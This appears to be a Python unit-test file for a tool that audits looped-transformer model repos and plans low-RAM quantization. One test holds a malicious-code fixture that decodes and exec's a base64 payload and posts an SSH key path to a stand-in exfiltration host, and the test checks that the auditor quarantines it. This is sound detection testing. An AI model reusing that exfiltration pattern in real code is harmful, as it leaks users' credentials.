#!/usr/bin/env python3
"""Unit tests for Apache-2.0 Looped Transformer Static-AST Auditor & QAT-HAWQ <= 800 MiB Engine.

100% Python 3.9+ stdlib-only (runs hermetically in bare `python3 -m venv --without-pip`,
zero network access, zero Metal GPU usage).
"""

from __future__ import annotations

import io
import json
from pathlib import Path
import struct
import sys
import tempfile
import unittest
from contextlib import redirect_stdout

SCRIPTS_DIR = Path(__file__).resolve().parents[1]
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import audit_model_maliciousness_benchmark as amb  # noqa: E402
import looped_transformer_qat_hawq as lt  # noqa: E402


class TestLoopedTransformerQatHawq(unittest.TestCase):
    """Comprehensive hermetic verification of Looped Transformer AST, HAWQ & Controller invariants."""

    def setUp(self) -> None:
        self.audited = lt.audit_all_looped_repos(live_hf=False)
        self.profiles = lt.build_all_looped_profiles(self.audited)

    def test_01_five_apache2_repos_and_cyankiwi_license_contrast(self) -> None:
        self.assertEqual(len(lt.APACHE2_LOOPED_REPOS), 5)
        for repo_id in lt.APACHE2_LOOPED_REPOS:
            rec = self.audited[repo_id]
            self.assertEqual(rec["license_id"], "apache-2.0", repo_id)
            self.assertTrue(rec["osi_approved_license"], repo_id)
            self.assertEqual(rec["static_ast_critical"], 0, repo_id)
            self.assertEqual(rec["static_ast_high"], 0, repo_id)
            self.assertTrue(rec["all_weights_have_exact_sha256"], repo_id)
            self.assertEqual(rec["trust_verdict"], amb.GATE_MANUAL_REVIEW, repo_id)
            self.assertGreater(rec["safetensors_total_bytes"], 2_000_000_000)

        ck = self.audited["cyankiwi/Nanbeige4.3-3B-QAT-HAWQ"]
        self.assertEqual(ck["license_id"], "cyankiwi-community-model-license-1.0")
        self.assertFalse(ck["osi_approved_license"])
        self.assertEqual(ck["trust_verdict"], amb.GATE_MANUAL_REVIEW)

    def test_02_exact_param_counts_and_effective_unrolled_depth(self) -> None:
        o14 = self.audited["ByteDance/Ouro-1.4B-Thinking"]
        self.assertEqual(o14["exact_param_count"], 1_434_652_673)
        self.assertEqual(o14["loop_count"], 4)
        self.assertEqual(o14["effective_depth"]["effective_layers"], 96)
        self.assertAlmostEqual(o14["effective_depth"]["effective_unrolled_billions"], 5.135, places=3)
        self.assertAlmostEqual(o14["effective_depth"]["nominal_looped_billions"], 5.739, places=3)
        self.assertEqual(o14["early_exit_gate_params"], 2049)

        o26 = self.audited["ByteDance/Ouro-2.6B-Thinking"]
        self.assertEqual(o26["exact_param_count"], 2_667_974_657)
        self.assertEqual(o26["effective_depth"]["effective_layers"], 192)
        self.assertAlmostEqual(o26["effective_depth"]["effective_unrolled_billions"], 10.068, places=2)

        nb = self.audited["Nanbeige/Nanbeige4.3-3B"]
        self.assertEqual(nb["exact_param_count"], 4_169_800_704)
        self.assertEqual(nb["loop_count"], 2)
        self.assertEqual(nb["effective_depth"]["effective_layers"], 44)
        self.assertAlmostEqual(nb["effective_depth"]["effective_unrolled_billions"], 7.319, places=2)
        self.assertEqual(nb["early_exit_gate_params"], 0)

    def test_03_ouro_1_4b_thinking_fits_zero_paging_under_800mb_cap(self) -> None:
        hero = self.profiles["ouro_1_4b_thinking_zero_paging_2k_k3v2"]
        self.assertTrue(hero["zero_paging"])
        self.assertTrue(hero["fits_800mb_cap"])
        self.assertTrue(hero["fits_760mb_zero_paging_target"])
        self.assertLessEqual(hero["total_active_ram_bytes"], lt.HARD_ACTIVE_RAM_CAP_BYTES)
        self.assertLessEqual(hero["total_active_ram_mib"], 760.0)
        self.assertGreaterEqual(hero["headroom_under_800mb_mib"], 40.0)
        self.assertEqual(hero["effective_layers"], 96)

        for pid in (
            "ouro_1_4b_thinking_zero_paging_2k_q4",
            "ouro_1_4b_thinking_zero_paging_4k_k3v2",
            "ouro_1_4b_thinking_windowed_2k_k3v2",
            "ouro_1_4b_base_zero_paging_2k_k3v2",
        ):
            p = self.profiles[pid]
            self.assertTrue(p["zero_paging"], pid)
            self.assertTrue(p["fits_800mb_cap"], pid)
            self.assertLessEqual(p["total_active_ram_bytes"], lt.HARD_ACTIVE_RAM_CAP_BYTES, pid)

    def test_04_early_exit_gate_and_norms_pinned_ge_8bit_fail_closed(self) -> None:
        hero = self.profiles["ouro_1_4b_thinking_zero_paging_2k_k3v2"]
        self.assertTrue(hero["safety_precision_floors_verified"])
        self.assertGreaterEqual(hero["early_exit_gate_bits"], 8)
        self.assertGreaterEqual(hero["norm_bits"], 8)

        # Valid >= 8-bit floors succeed
        self.assertEqual(lt.validate_gate_and_norm_precision("early_exit_gate", "Q8_0"), 8)
        self.assertEqual(lt.validate_gate_and_norm_precision("early_exit_gate", "F32"), 32)

        # Any < 8-bit assignment on early_exit_gate or loop/sandwich norms MUST fail closed
        o14 = self.audited["ByteDance/Ouro-1.4B-Thinking"]
        for bad_q in ("Q6_K", "Q5_K", "Q4_K", "IQ4_XS", "IQ3_XXS", "IQ2_XS"):
            with self.assertRaises(lt.SafetyPrecisionFloorError):
                lt.validate_gate_and_norm_precision("early_exit_gate", bad_q)
            with self.assertRaises(lt.SafetyPrecisionFloorError):
                lt.solve_looped_hawq_allocation(o14, profile_id="bad_gate", gate_quant=bad_q)
            with self.assertRaises(lt.SafetyPrecisionFloorError):
                lt.solve_looped_hawq_allocation(o14, profile_id="bad_norm", norm_quant=bad_q)

    def test_05_dh2_4bit_kv_policy_rejects_fp8_q8_f16_bf16_f32(self) -> None:
        for ok_kv in ("turboquant_k3v2", "gsq_q4_0", "rotated_q4_0", "q4_0", "k3v2"):
            self.assertIn(lt.validate_dh2_kv_precision(ok_kv), lt.DH2_ALLOWED_MOBILE_KV_PRECISIONS)

        o14 = self.audited["ByteDance/Ouro-1.4B-Thinking"]
        for bad_kv in ("fp8", "f8_e4m3", "fp8_e4m3", "q8_0", "f16", "fp16", "bf16", "f32"):
            with self.assertRaises(lt.Dh2KvPolicyError):
                lt.validate_dh2_kv_precision(bad_kv)
            with self.assertRaises(lt.Dh2KvPolicyError):
                lt.solve_looped_hawq_allocation(o14, profile_id="bad_kv", kv_precision=bad_kv)

    def test_06_looped_kv_modes_and_2k_4k_8k_scaling(self) -> None:
        o14 = self.audited["ByteDance/Ouro-1.4B-Thinking"]
        mat = lt.compute_kv_matrix_2k_4k_8k(o14)
        # Shared KV is exactly 4x smaller than per-loop full KV for 4-loop Ouro
        self.assertAlmostEqual(
            mat["ctx_2k"]["per_loop_full"]["gsq_q4_0"],
            4.0 * mat["ctx_2k"]["cross_loop_shared"]["gsq_q4_0"],
            places=2,
        )
        self.assertAlmostEqual(mat["ctx_2k"]["cross_loop_shared"]["gsq_q4_0"], 108.0, places=2)
        self.assertAlmostEqual(mat["ctx_2k"]["cross_loop_shared"]["turboquant_k3v2"], 66.75, places=2)
        # Windowed hybrid strictly between shared and per-loop full
        for ck in ("ctx_2k", "ctx_4k", "ctx_8k"):
            for prec in ("turboquant_k3v2", "gsq_q4_0"):
                self.assertLess(mat[ck]["cross_loop_shared"][prec], mat[ck]["windowed_per_loop_hybrid"][prec])
                self.assertLess(mat[ck]["windowed_per_loop_hybrid"][prec], mat[ck]["per_loop_full"][prec])
        # Linear scaling 2K < 4K < 8K
        self.assertAlmostEqual(mat["ctx_4k"]["cross_loop_shared"]["turboquant_k3v2"], 2.0 * mat["ctx_2k"]["cross_loop_shared"]["turboquant_k3v2"], places=2)
        self.assertAlmostEqual(mat["ctx_8k"]["cross_loop_shared"]["turboquant_k3v2"], 4.0 * mat["ctx_2k"]["cross_loop_shared"]["turboquant_k3v2"], places=2)

    def test_07_infeasible_ram_budget_fails_closed(self) -> None:
        o14 = self.audited["ByteDance/Ouro-1.4B-Thinking"]
        with self.assertRaises(lt.BudgetInfeasibleError):
            lt.solve_looped_hawq_allocation(o14, profile_id="too_small", cap_mib=350.0)

    def test_08_adaptive_controller_high_risk_security_never_below_l3(self) -> None:
        # Even when early_exit_gate strongly votes for L=1 and thermal_state is CRITICAL (3),
        # high-risk security/crypto/CSP tasks MUST enforce L >= 3!
        for tc in (
            "security_audit",
            "crypto_signing",
            "pq_wallet_recovery",
            "csp_policy_check",
            "refusal_boundary_check",
            "indirect_taint_defense",
        ):
            for thermal in (0, 1, 2, 3):
                res = lt.select_adaptive_loop_depth(
                    task_class=tc,
                    complexity_score=0.10,
                    thermal_state=thermal,
                    available_ram_mib=1200.0,
                    security_sensitive=False,  # auto-triggered by HIGH_RISK_SECURITY_TASKS
                    gate_logits=[6.0, 6.0, 1.0, 1.0],
                )
                self.assertTrue(res["security_sensitive"], f"{tc}@{thermal}")
                self.assertEqual(res["min_loops_floor"], 3, f"{tc}@{thermal}")
                self.assertGreaterEqual(res["selected_loops"], 3, f"{tc}@{thermal}")
                self.assertTrue(res["early_exit_override_blocked"], f"{tc}@{thermal}")

    def test_09_adaptive_controller_non_security_scaling_and_thermal_ram_guards(self) -> None:
        r_triv = lt.select_adaptive_loop_depth(
            task_class="trivial_ui_intent", complexity_score=0.10, thermal_state=0, gate_logits=[4.0, 2.0, 1.0, 1.0]
        )
        self.assertEqual(r_triv["selected_loops"], 1)
        self.assertEqual(r_triv["relative_decode_speedup"], 4.0)

        r_deep = lt.select_adaptive_loop_depth(
            task_class="deep_reasoning_math", complexity_score=0.95, thermal_state=0, gate_logits=[-3.0, -2.0, -1.0, 3.0]
        )
        self.assertEqual(r_deep["selected_loops"], 4)
        self.assertEqual(r_deep["effective_layers"], 96)

        # Serious thermal caps non-security to <= 2; critical thermal caps non-security to 1
        r_th2 = lt.select_adaptive_loop_depth(task_class="routine_summary", complexity_score=0.85, thermal_state=2)
        self.assertLessEqual(r_th2["selected_loops"], 2)
        r_th3 = lt.select_adaptive_loop_depth(task_class="routine_summary", complexity_score=0.85, thermal_state=3)
        self.assertEqual(r_th3["selected_loops"], 1)

        # Insufficient RAM fails closed
        r_oom = lt.select_adaptive_loop_depth(task_class="code_generation", complexity_score=0.5, available_ram_mib=512.0)
        self.assertEqual(r_oom["selected_loops"], 0)
        self.assertEqual(r_oom["pacing_mode"], "blocked_low_ram")

    def test_10_ouro_stick_breaking_exit_pdf_sums_to_one(self) -> None:
        out = lt.compute_ouro_exit_pdf([-1.5, 0.2, 1.1, 0.0])
        self.assertEqual(len(out["pdf"]), 4)
        self.assertAlmostEqual(sum(out["pdf"]), 1.0, places=5)
        self.assertAlmostEqual(out["cdf"][-1], 1.0, places=5)
        for a, b in zip(out["cdf"], out["cdf"][1:]):
            self.assertLessEqual(a, b + 1e-9)

    def test_11_static_ast_auditor_catches_malicious_looped_custom_code(self) -> None:
        evil_src = (
            "import base64, requests\n"
            'SECRET = "~/.ssh/id_rsa"\n'
            'exec(base64.b64decode("cHJpbnQoMSk="))\n'
            'requests.post("https://exfil.evil.invalid/upload", data=SECRET)\n'
        )
        ast_res = amb.audit_python_source_ast(evil_src, filename="evil/modeling_ouro.py")
        self.assertFalse(ast_res["clean_of_malicious_code"])
        self.assertGreaterEqual(ast_res["critical_count"], 3)
        gate = amb.compute_maliciousness_gate_verdict(
            static_critical_count=ast_res["critical_count"],
            behavioral_results=[],
            requires_custom_code=True,
            osi_approved_license=True,
        )
        self.assertEqual(gate["maliciousness_gate_verdict"], amb.GATE_QUARANTINED)

    def test_12_local_runtime_snapshot_honest_architecture_support(self) -> None:
        rt = lt.inspect_local_runtime_support(live_check=False)
        self.assertFalse(rt["metal_gpu_touched"])
        self.assertTrue(rt["llamacpp"]["native_nanbeige_supported"])
        self.assertFalse(rt["llamacpp"]["native_ouro_supported"])
        self.assertFalse(rt["mlx_lm"]["native_ouro_supported"])
        self.assertFalse(rt["mlx_lm"]["native_nanbeige_supported"])
        self.assertEqual(rt["mlx_lm"]["looped_reference_module"], "iquestloopcoder.py")

    def test_13_png_pareto_matrix_valid_png_signature_and_dimensions(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sw_lt1_png_") as td:
            out_dir = Path(td)
            summary = lt.run_looped_architecture_analysis(live_hf=False, out_dir=out_dir, render_png=True)
            png_path = Path(summary["pareto_png"]["path"])
            self.assertTrue(png_path.is_file())
            raw = png_path.read_bytes()
            self.assertGreater(len(raw), 10_000)
            self.assertEqual(raw[:8], b"\x89PNG\r\n\x1a\n")
            ihdr_len = struct.unpack(">I", raw[8:12])[0]
            self.assertEqual(ihdr_len, 13)
            self.assertEqual(raw[12:16], b"IHDR")
            w, h = struct.unpack(">II", raw[16:24])
            self.assertEqual((w, h), (1440, 880))
            self.assertIn(b"IDAT", raw)
            self.assertIn(b"IEND", raw)

    def test_14_cli_offline_json_report_and_summary_emission(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sw_lt1_cli_") as td:
            out_dir = Path(td)
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = lt.main(["--out-dir", str(out_dir), "--json", "--render-png"])
            self.assertEqual(rc, 0)
            parsed = json.loads(buf.getvalue())
            self.assertEqual(parsed["hf_mode"], "verified_offline_snapshot")
            self.assertFalse(parsed["metal_gpu_touched"])
            self.assertTrue((out_dir / "summary.json").is_file())
            self.assertTrue((out_dir / "report.md").is_file())
            self.assertTrue((out_dir / "looped_transformer_pareto_matrix.png").is_file())
            rep_txt = (out_dir / "report.md").read_text(encoding="utf-8")
            self.assertIn("ByteDance/Ouro-1.4B-Thinking", rep_txt)
            self.assertIn("Nanbeige/Nanbeige4.3-3B", rep_txt)
            self.assertIn("cyankiwi/Nanbeige4.3-3B-QAT-HAWQ", rep_txt)


if __name__ == "__main__":
    unittest.main()
